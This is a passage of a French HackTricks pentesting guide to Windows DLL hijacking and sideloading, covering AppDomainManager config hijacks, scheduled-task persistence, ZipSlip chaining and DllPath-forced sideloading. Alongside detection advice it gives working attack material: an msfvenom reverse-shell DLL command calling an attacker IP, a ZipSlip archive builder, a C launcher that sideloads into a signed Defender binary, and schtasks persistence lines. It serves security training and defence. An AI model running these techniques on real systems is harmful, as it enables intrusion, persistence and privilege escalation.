# <span class="translation-source-anchor" id="dll-hijacking"></span>Détournement de DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Le détournement de DLL consiste à manipuler une application de confiance pour qu’elle charge une DLL malveillante. Ce terme englobe plusieurs tactiques comme le **spoofing de DLL, l’injection et le side-loading**. Il est principalement utilisé pour l’exécution de code et l’établissement de la persistance et, plus rarement, pour l’escalade de privilèges. Bien que l’accent soit mis ici sur l’escalade, la méthode de détournement reste la même, quels que soient les objectifs.

### <span class="translation-source-anchor" id="common-techniques"></span>Techniques courantes

Plusieurs méthodes sont utilisées pour le détournement de DLL, chacune étant plus ou moins efficace selon la stratégie de chargement des DLL de l’application :<sup>[[4]](#references)</sup>

1. **Remplacement de DLL** : remplacer une DLL légitime par une DLL malveillante, éventuellement en utilisant le proxying de DLL pour préserver les fonctionnalités de la DLL d’origine.
2. **Détournement de l’ordre de recherche des DLL** : placer la DLL malveillante dans un chemin de recherche situé avant celui de la DLL légitime, en exploitant le schéma de recherche de l’application.
3. **Détournement par DLL fantôme** : créer une DLL malveillante que l’application chargera en croyant qu’il s’agit d’une DLL requise inexistante.
4. **Redirection de DLL** : modifier des paramètres de recherche comme `%PATH%` ou les fichiers `.exe.manifest` / `.exe.local` afin de diriger l’application vers la DLL malveillante.
5. **Remplacement de DLL WinSxS** : remplacer la DLL légitime par son équivalent malveillant dans le répertoire WinSxS, une méthode souvent associée au side-loading de DLL.
6. **Détournement de DLL par chemin relatif** : placer la DLL malveillante dans un répertoire contrôlé par l’utilisateur avec l’application copiée, ce qui s’apparente aux techniques d’exécution par proxy binaire.

Une application peut également implémenter son **propre chargeur de DLL**. Un processus privilégié peut énumérer un répertoire enfant, comme `Libraries` ou `Plugins`, et transmettre une DLL sélectionnée à un processus auxiliaire, indépendamment de l’ordre de recherche normal des DLL de Windows. Si un autre compte peut créer des fichiers dans ce répertoire précis, considérez cela comme une piste à examiner : confirmez l’identité du processus, la liste de contrôle d’accès (ACL) effective du répertoire, la règle de sélection des fichiers et l’existence d’une opération de chargement accessible. Un répertoire accessible en écriture à côté d’un exécutable ne prouve pas que le processus y charge des DLL.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Greffage d’importations PE après installation

Le side-loading classique laisse le PE de confiance inchangé et détourne la résolution des noms de DLL. Le **greffage d’importations** modifie plutôt un PE déjà chargé par le programme de confiance. L’attaquant ajoute un descripteur d’importation ainsi que les entrées de recherche/IAT associées à une DLL contrôlée par l’attaquant. Lorsque Windows résout récursivement cette dépendance, il mappe la DLL ajoutée et exécute son code d’initialisation au sein du processus par ailleurs légitime. Il s’agit d’une modification d’un PE sur disque, et non de la même opération que le remplacement, à l’exécution, d’un pointeur de fonction IAT actif par un hook.<sup>[[31]](#references)[[32]](#references)</sup>

Le PE modifié peut être une DLL intermédiaire du fournisseur plutôt que l’exécutable lancé par l’utilisateur ou le Planificateur de tâches. Voici une chaîne réutilisable :<sup>[[32]](#references)</sup>

1. Copiez l’exécutable légitime et ses dépendances dans un répertoire contrôlé par l’attaquant.
2. Modifiez les structures d’importation d’une dépendance pour qu’elles référencent la DLL malveillante, tout en conservant les exports attendus de la dépendance et son comportement normal.
3. Configurez un mécanisme de démarrage automatique ou une tâche planifiée pour lancer l’exécutable légitime. Le chargeur mappe la dépendance modifiée, puis la DLL nouvellement importée. Consultez [l’escalade de privilèges avec Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) pour l’énumération des tâches.
4. Évitez les opérations coûteuses dans `DllMain` ; le chargeur observé a créé un thread de travail et a poursuivi le déchiffrement par étapes dans ce thread.

Cela diffère d’une compromission de la chaîne d’approvisionnement du côté du fournisseur lorsque le paquet du fournisseur est intact et que la modification des importations a lieu après l’installation. Examinez chaque module du répertoire préparé, et pas seulement l’EXE hôte : comparez les listes d’importation et les hachages des dépendances avec ceux d’une installation connue comme saine, vérifiez les signatures et enquêtez sur les binaires du fournisseur lancés depuis des emplacements accessibles en écriture inattendus, tels que `C:\ProgramData`. Une tâche planifiée qui pointe vers une copie d’un rapporteur de plantage ou d’un programme de mise à jour dans un tel répertoire constitue une piste particulièrement utile.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Détournement d’AppDomainManager (`<exe>.config` + assembly de l’attaquant)

Le sideloading classique de DLL n’est pas le seul moyen de faire charger du code contrôlé par l’attaquant à un processus de confiance **.NET Framework**. Si l’exécutable cible est une application **managée**, le CLR consulte également un **fichier de configuration d’application** portant le nom de l’exécutable (par exemple, `Setup.exe.config`). Ce fichier peut définir un **AppDomainManager** personnalisé. Si la configuration pointe vers un assembly contrôlé par l’attaquant placé à côté de l’EXE, le CLR le charge **avant le chemin d’exécution normal de l’application** et l’exécute dans le processus de confiance.<sup>[[24]](#references)</sup>

Selon le schéma de configuration .NET Framework de Microsoft, `<appDomainManagerAssembly>` et `<appDomainManagerType>` doivent tous deux être présents pour que le gestionnaire personnalisé soit utilisé.<sup>[[16]](#references)[[17]](#references)</sup>

Configuration minimale :

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Gestionnaire minimal :

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Notes pratiques :
- Cette technique relève **spécifiquement de .NET Framework**. Elle dépend de l’analyse de la configuration CLR, et non de l’ordre de recherche des DLL Win32.
- L’hôte doit réellement être un **EXE managé**. Pour un triage rapide : `sigcheck -m target.exe`, `corflags target.exe`, ou recherchez l’**en-tête d’exécution CLR** dans les métadonnées PE.
- Le nom du fichier de configuration doit correspondre exactement à celui de l’exécutable (`<binary>.config`) et se trouve généralement **à côté de l’EXE**.
- Cette technique est utile avec des **binaires Microsoft/de fournisseurs signés**, car l’EXE de confiance reste intact tandis que l’assembly managé malveillant s’exécute dans le processus.
- Si vous avez déjà accès en écriture à un répertoire d’installation/de mise à jour, le détournement d’AppDomainManager peut servir de **première étape**, suivie d’un sideloading classique de DLL ou d’un chargement réflexif pour les étapes suivantes.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Type AppDomainManager signé utilisé comme gadget de fichier de configuration

Le détournement de configuration AppDomainManager habituel ci-dessus pointe vers un assembly de l’attaquant. Une autre voie dans .NET Framework utilise un **assembly signé**, placé à côté de l’hôte ou pouvant être résolu autrement, dont le type de gestionnaire lit des données annexes contrôlées par l’attaquant. L’attaquant doit toujours contrôler le fichier `.exe.config` adjacent à l’hôte managé ainsi que les fichiers secondaires ; la signature de l’assembly sélectionné ne rend pas sûre son entrée de configuration. Le mécanisme de configuration repose sur le comportement établi d’AppDomainManager, tandis que l’enchaînement avec le type signé décrit ci-dessous a été observé lors de l’analyse de NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Dans cet enchaînement, la configuration sélectionne `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` depuis `Microsoft.HostIntegration.Connectors`. Son initialisation recherche `fabric.config` dans le répertoire de l’application. Une entrée `customType` nomme `System.Resources.ResXResourceSet` et fournit `Resources.resx` comme argument de son constructeur, ce qui permet d’atteindre un analyseur de ressources sans fournir de DLL de gestionnaire créée par l’attaquant. Cela nécessite que l’assembly signé lié à AppFabric et les classes du framework nommées puissent être résolus sur la cible ; ce n’est pas une propriété universelle de tout EXE managé.<sup>[[35]](#references)</sup> Un AppDomainManager configuré nécessite également une application en confiance totale ; sinon, le CLR lève une `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Le contenu de `Resources.resx` est le point de désérialisation, et non un simple fichier de données ; voir [RESX vers BinaryFormatter et XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Dans l’étape rapportée, le chargeur XAML dérivait également sa clé AES du hachage SHA-256 de la **ligne de commande complète de l’hôte passée en minuscules**, et utilisait les 16 premiers octets du blob décodé comme IV. Rejouer les fichiers avec une ligne de commande différente fait donc échouer le déchiffrement avant le chargement du XAML suivant.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager comme téléchargeur + amorçage par tâche planifiée

Un schéma d’intrusion pratique consiste à associer l’EXE managé de confiance à la fois à un fichier `*.config` malveillant et à une DLL AppDomainManager malveillante qui sert uniquement de **petit programme d’amorçage** :<sup>[[25]](#references)</sup>

1. L’utilisateur lance un programme d’installation ou de mise à jour .NET signé depuis un emplacement crédible tel que `%USERPROFILE%\Downloads`.
2. Le fichier de configuration adjacent amène le CLR à charger l’assembly de l’attaquant **avant** le démarrage de la logique de l’application légitime.
3. Le gestionnaire malveillant effectue un **contrôle du chemin** (par exemple, ne poursuivre que si l’EXE hôte s’exécute depuis `Downloads`, et ne permettre l’exécution de la deuxième étape que depuis `%LOCALAPPDATA%`).
4. Si la vérification réussit, il télécharge la charge utile réelle dans un chemin accessible en écriture par l’utilisateur, tel que `%LOCALAPPDATA%\PerfWatson2.exe`, et établit la persistance avec une tâche planifiée.

Pourquoi cette variante est importante :
- L’EXE hôte signé reste inchangé ; un triage qui se contente de calculer le hachage du binaire principal peut donc passer à côté de la compromission.
- Les mesures simples d’**anti-analyse basées sur le chemin** sont courantes : déplacer le trio ZIP/EXE/DLL vers le Bureau, Temp ou un chemin de bac à sable peut volontairement interrompre la chaîne.
- La DLL AppDomainManager de première étape peut rester minuscule et peu bruyante, tandis que le véritable implant est récupéré plus tard.

Exemple minimal de persistance fréquemment observé avec ce schéma :

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes :
- ` /rl highest` signifie **le niveau le plus élevé disponible** pour cet utilisateur/cette session ; cela ne garantit pas à lui seul une élévation au niveau SYSTEM.
- Cette technique est souvent mieux classée comme **exécution/persistance par abus de configuration .NET** que comme un détournement classique de l’ordre de recherche de DLL manquante, même si les opérateurs enchaînent fréquemment les deux.

Pivots de détection :
- Exécutables .NET signés lancés depuis des **répertoires d’extraction ZIP**, `Downloads`, `%TEMP%` ou d’autres dossiers accessibles en écriture par l’utilisateur, avec un fichier `<exe>.config` **placé à côté**.
- Nouvelles tâches planifiées dont l’action pointe vers `%LOCALAPPDATA%`, `%APPDATA%` ou `Downloads` et dont les noms imitent ceux des programmes de mise à jour de navigateurs ou de fournisseurs.
- Processus d’amorçage managés de courte durée qui téléchargent immédiatement un autre EXE, puis lancent `schtasks.exe`.
- Échantillons qui se terminent prématurément si le chemin de l’exécutable ne correspond pas à un répertoire attendu du profil utilisateur.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Détourner une tâche planifiée existante pour relancer la chaîne de sideloading

Pour assurer la persistance, ne cherchez pas uniquement à **créer une nouvelle tâche**. Certains groupes d’intrusion attendent qu’un programme d’installation légitime crée une **tâche normale de mise à jour**, puis **réécrivent l’action de la tâche** afin que le nom, l’auteur et le déclencheur existants restent familiers aux défenseurs.

Flux de travail réutilisable :
1. Installez/lancez le logiciel légitime et identifiez la tâche qu’il crée normalement.
2. Exportez le XML de la tâche et notez les valeurs actuelles de `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Remplacez uniquement l’action afin que la tâche lance votre **EXE hôte de confiance** depuis un répertoire de staging accessible en écriture par l’utilisateur, lequel effectue ensuite un sideload ou charge la véritable charge utile via AppDomain.
4. Réenregistrez la tâche sous le même nom au lieu de créer un nouvel artefact de persistance manifeste.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Pourquoi c’est plus furtif :
- Le nom de la tâche peut toujours sembler légitime (par exemple, celui d’un programme de mise à jour d’un fournisseur).
- Le **service Planificateur de tâches** la lance, de sorte que la validation du parent/des ancêtres voit souvent la chaîne de planification attendue plutôt que `explorer.exe`.
- Les équipes DFIR qui recherchent uniquement les **nouveaux noms de tâches** peuvent manquer une tâche dont l’enregistrement existait déjà, mais dont l’action pointe maintenant vers `%LOCALAPPDATA%`, `%APPDATA%` ou un autre chemin contrôlé par l’attaquant.

Axes de recherche rapides :
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Comparez les fichiers XML `C:\Windows\System32\Tasks\*` et les métadonnées `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` à une référence de base.
- Déclenchez une alerte lorsqu’une **tâche de mise à jour au nom de fournisseur** s’exécute depuis des **répertoires accessibles en écriture par l’utilisateur** ou lance un fichier EXE .NET avec un fichier `*.config` situé à côté.

> [!TIP]
> Pour découvrir une chaîne étape par étape qui combine le staging HTML, les configurations AES-CTR et les implants .NET avec le DLL sideloading, consultez le processus ci-dessous.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Associer une étape chargée par side-loading à la ligne de commande du service

Une DLL chargée par side-loading peut exiger davantage que le fichier EXE hôte et le nom de DLL attendus. Mandiant a décrit un chargeur qui associe le déchiffrement de la charge utile à un argument de ligne de commande et au nom de l’exécutable hôte.<sup>[[33]](#references)</sup> Dans une chaîne ultérieure reposant sur un service, un hôte légitime copié a chargé un fichier `mscoree.dll` voisin, qui exportait `LockClrVersion` et ne déchiffrait son étape intégrée qu’après avoir dérivé une clé AES-128 à partir de l’argument du service et du nom de base de l’exécutable hôte. Chaque entrée était tronquée ou complétée par des octets NUL jusqu’à atteindre 16 octets ; la clé octet par octet était `argument XOR embedded_key XOR executable_basename`, puis la charge utile était déchiffrée avec AES-CBC, sans bourrage. Renommer l’hôte ou le lancer sans l’argument attendu modifie la clé et empêche le déchiffrement de cette étape, même si la DLL se charge toujours. Lors de la reproduction ou de l’analyse de cette variante, conservez exactement l’argument de ligne de commande et le nom de base.<sup>[[34]](#references)</sup>

Il s’agit d’un **verrou de charge utile superposé au DLL side-loading ordinaire**, et non d’une nouvelle règle d’ordre de recherche des DLL ni, à lui seul, d’un mécanisme d’élévation de privilèges. Le contexte de sécurité du service détermine le niveau de privilèges obtenu. Le [flux de travail C2 via les problèmes/fichiers GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) documente séparément le transport ultérieur.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Trouver les DLL manquantes

La méthode la plus courante pour trouver les DLL manquantes sur un système consiste à lancer [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) de Sysinternals, en **définissant** les **2 filtres suivants** :

![Techniques courantes - Trouver les DLL manquantes : la méthode la plus courante pour trouver les DLL manquantes sur un système consiste à lancer procmon de Sysinternals, en définissant les 2 filtres suivants](<../../../images/image (961).png>)

![Techniques courantes - Trouver les DLL manquantes : la méthode la plus courante pour trouver les DLL manquantes sur un système consiste à lancer procmon de Sysinternals, en définissant les 2 filtres suivants](<../../../images/image (230).png>)

et afficher uniquement l’**activité du système de fichiers** :

![Techniques courantes - Trouver les DLL manquantes : et afficher uniquement l’activité du système de fichiers](<../../../images/image (153).png>)

Si vous cherchez des **DLL manquantes en général**, laissez-le **tourner** pendant quelques **secondes**.\
Si vous cherchez une **DLL manquante dans un exécutable spécifique**, ajoutez un autre filtre, tel que **"Process Name" "contains" `<exec name>`**, exécutez-le, puis arrêtez la capture des événements.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Exploiter les DLL manquantes

Pour élever vos privilèges, recherchez une **DLL qu’un processus privilégié tente de charger** depuis un emplacement dans lequel vous pouvez écrire. Cela peut se produire lorsque vous contrôlez un répertoire recherché avant celui qui contient la DLL légitime, ou lorsque la DLL demandée n’existe pas et que vous pouvez écrire dans l’un des répertoires recherchés.

### <span class="translation-source-anchor" id="dll-search-order"></span>Ordre de recherche des DLL

**Vous trouverez dans la** [**documentation Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **la manière dont les DLL sont précisément chargées.**

Les **applications Windows** recherchent les DLL en suivant un ensemble de **chemins de recherche prédéfinis**, selon une séquence particulière. Le détournement de DLL se produit lorsqu’une DLL malveillante est placée stratégiquement dans l’un de ces répertoires, de façon à être chargée avant la DLL authentique. Pour éviter cela, il faut s’assurer que l’application utilise des chemins absolus lorsqu’elle fait référence aux DLL dont elle a besoin.

Vous pouvez voir ci-dessous l’**ordre de recherche des DLL sur les systèmes 32 bits** :

1. Le répertoire depuis lequel l’application a été chargée.
2. Le répertoire système. Utilisez la fonction [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) pour obtenir le chemin de ce répertoire.(_C:\Windows\System32_)
3. Le répertoire système 16 bits. Il n’existe aucune fonction permettant d’obtenir le chemin de ce répertoire, mais il est recherché. (_C:\Windows\System_)
4. Le répertoire Windows. Utilisez la fonction [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) pour obtenir le chemin de ce répertoire.
   1. (_C:\Windows_)
5. Le répertoire courant.
6. Les répertoires répertoriés dans la variable d’environnement PATH. Notez que cela n’inclut pas le chemin propre à l’application spécifié par la clé de registre **App Paths**. La clé **App Paths** n’est pas utilisée lors du calcul du chemin de recherche des DLL.

Il s’agit de l’ordre de recherche **par défaut**, avec **SafeDllSearchMode** activé. Lorsqu’il est désactivé, le répertoire courant passe en deuxième position. Pour désactiver cette fonctionnalité, créez la valeur de registre **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** et définissez-la sur 0 (elle est activée par défaut).

Si la fonction [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) est appelée avec **LOAD_WITH_ALTERED_SEARCH_PATH**, la recherche commence dans le répertoire du module exécutable que **LoadLibraryEx** charge.

Enfin, une DLL peut être chargée par chemin absolu plutôt que par nom. Dans ce cas, Windows recherche la DLL elle-même uniquement à cet emplacement ; les dépendances demandées par nom suivent toujours l’ordre de recherche applicable.

Il existe d’autres moyens de modifier l’ordre de recherche, mais je ne vais pas les expliquer ici.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Enchaîner une écriture arbitraire de fichier avec le détournement d’une DLL manquante

**Technique associée :** [changement de point de montage soumis à un oplock contre une remédiation privilégiée](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Utilisez les filtres de **ProcMon** (`Process Name` = EXE cible, `Path` se termine par `.dll`, `Result` = `NAME NOT FOUND`) pour collecter les noms de DLL que le processus recherche sans les trouver.<sup>[[14]](#references)</sup>
2. Si le binaire s’exécute selon un **planning ou en tant que service**, déposer une DLL portant l’un de ces noms dans le **répertoire de l’application** (entrée n° 1 de l’ordre de recherche) la fera charger lors de la prochaine exécution. Dans un cas impliquant un scanner .NET, le processus recherchait `hostfxr.dll` dans `C:\samples\app\` avant de charger la copie réelle depuis `C:\Program Files\dotnet\fxr\...`.
3. Créez une DLL de charge utile (par exemple, un reverse shell) avec n’importe quel export : `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Si votre primitive est une **écriture arbitraire de type ZipSlip**, créez une archive ZIP dont une entrée sort du répertoire d’extraction, afin que la DLL soit déposée dans le dossier de l’application :

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Remettez l’archive dans la boîte de réception/le partage surveillé ; lorsque la tâche planifiée relance le processus, celui-ci charge la DLL malveillante et exécute votre code avec le compte de service.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Placement piloté par la configuration dans un répertoire de chargement latéral de DLL

Une **configuration des ressources** récupérée à distance, et pas seulement un manifeste de mise à jour exécutable, peut déterminer où un client enregistre les fichiers téléchargés. Dans les versions concernées de Sogou Input Method pour Windows antérieures à la version 16.10, `SGTool.exe --appid=scdreg -update` récupérait par HTTP la configuration des icônes du dictionnaire de marque. La réponse utilisait AES-256-CBC avec une clé et un vecteur d’initialisation intégrés dans `SGTool.exe` ; le chiffrement n’authentifiait donc pas le serveur. Un attaquant contrôlant la résolution DNS ou la réponse HTTP pouvait fournir une configuration chiffrée de remplacement. Les URL de téléchargement, les valeurs `md5` correspondantes et les champs de destination `icon` pouvaient être modifiés simultanément ; la somme de contrôle validait les fichiers choisis par l’attaquant, et non leur provenance du fournisseur.<sup>[[36]](#references)</sup>

Suivez la chaîne **champ de configuration → fichier enregistré → déclencheur d’exécution**. Dans ce cas, les entrées d’icônes falsifiées enregistraient un exécutable signé sous `\SogouInput\Components\SogouComMgr.exe` et une DLL sous `\SogouInput\Components\libcef.dll`. Une installation ou un chargement ultérieur du composant lançait le gestionnaire substitué, qui chargeait la DLL adjacente. Une autre possibilité est que le gestionnaire légitime lance l’exécutable auxiliaire préparé dans un répertoire versionné `\Components\biz_center\<version_number>\` lors du traitement de `-invoke BizCenterComBundle BizCenterCom` ; l’exécutable auxiliaire charge alors latéralement la DLL voisine. Ces voies ne peuvent pas être utilisées simultanément : la première remplace le gestionnaire nécessaire à la seconde. Les deux peuvent perturber l’application, et une nouvelle version du composant peut contourner le répertoire versionné préparé. L’exécution se déroule dans le contexte du composant, et ne bénéficie pas intrinsèquement de privilèges élevés. Pour la question connexe de la frontière entre métadonnées et sommes de contrôle non authentifiées, consultez [le détournement du mécanisme de mise à jour automatique](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Forcer le chargement latéral via RTL_USER_PROCESS_PARAMETERS.DllPath

Une méthode avancée permettant d’influencer de manière déterministe le chemin de recherche des DLL d’un processus nouvellement créé consiste à définir le champ DllPath dans RTL_USER_PROCESS_PARAMETERS lors de la création du processus au moyen des API natives de ntdll. En fournissant ici un répertoire contrôlé par l’attaquant, il est possible de forcer un processus cible qui résout le nom d’une DLL importée (sans chemin absolu et sans utiliser les indicateurs de chargement sécurisés) à charger une DLL malveillante depuis ce répertoire.

Idée clé
- Créez les paramètres du processus avec RtlCreateProcessParametersEx et fournissez un DllPath personnalisé pointant vers votre dossier contrôlé (par exemple, le répertoire où se trouve votre dropper/décompresseur).
- Créez le processus avec RtlCreateUserProcess. Lorsque le binaire cible résout le nom d’une DLL, le chargeur consulte le DllPath fourni pendant la résolution, ce qui permet un chargement latéral fiable même lorsque la DLL malveillante ne se trouve pas dans le même répertoire que l’EXE cible.

Remarques/limites
- Cela affecte le processus enfant en cours de création ; c’est différent de SetDllDirectory, qui n’affecte que le processus actuel.
- La cible doit importer une DLL ou appeler LoadLibrary en utilisant son nom (sans chemin absolu et sans utiliser LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Les KnownDLLs et les chemins absolus codés en dur ne peuvent pas être détournés. Les exports transférés et SxS peuvent modifier l’ordre de priorité.

Exemple C minimal (ntdll, chaînes larges, gestion simplifiée des erreurs) :

<details>
<summary>Exemple C complet : forcer le chargement latéral d’une DLL via RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Exemple d’utilisation opérationnelle
- Placez un xmllite.dll malveillant (exportant les fonctions requises ou faisant office de proxy vers le fichier réel) dans votre répertoire DllPath.
- Lancez un binaire signé dont on sait qu’il recherche xmllite.dll par son nom à l’aide de la technique ci-dessus. Le chargeur résout l’importation via le DllPath fourni et effectue le sideloading de votre DLL.

Cette technique a été observée dans la nature pour mettre en place des chaînes de sideloading à plusieurs étapes : un lanceur initial dépose une DLL auxiliaire, qui lance ensuite un binaire signé par Microsoft et détournable, avec un DllPath personnalisé afin de forcer le chargement de la DLL de l’attaquant depuis un répertoire de staging.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Détournement d’AppDomainManager .NET via `.exe.config`

Pour les cibles **.NET Framework**, le sideloading peut être effectué **avant `Main()`** sans modifier la mémoire, en exploitant le fichier **`.exe.config`** adjacent à l’application. Au lieu de s’appuyer uniquement sur l’ordre de recherche des DLL Win32, l’attaquant place un EXE .NET légitime à côté d’un fichier de configuration malveillant et d’un ou plusieurs assemblys contrôlés par l’attaquant.

Fonctionnement de la chaîne :<sup>[[15]](#references)[[22]](#references)</sup>
1. L’EXE hôte démarre et le **CLR lit `<exe>.config`**.
2. Le fichier de configuration définit **`<appDomainManagerAssembly>`** et **`<appDomainManagerType>`** afin que le runtime instancie un `AppDomainManager` contrôlé par l’attaquant.
3. Le gestionnaire malveillant obtient une **exécution avant `Main()`** au sein du processus hôte de confiance.
4. Le même fichier de configuration peut forcer le CLR à résoudre d’abord les assemblys locaux (par exemple `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) et peut affaiblir la validation et la télémétrie du runtime sans modification inline du code.

Schéma de type campagne (l’imbrication exacte peut varier selon la directive ou la version du CLR) :

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
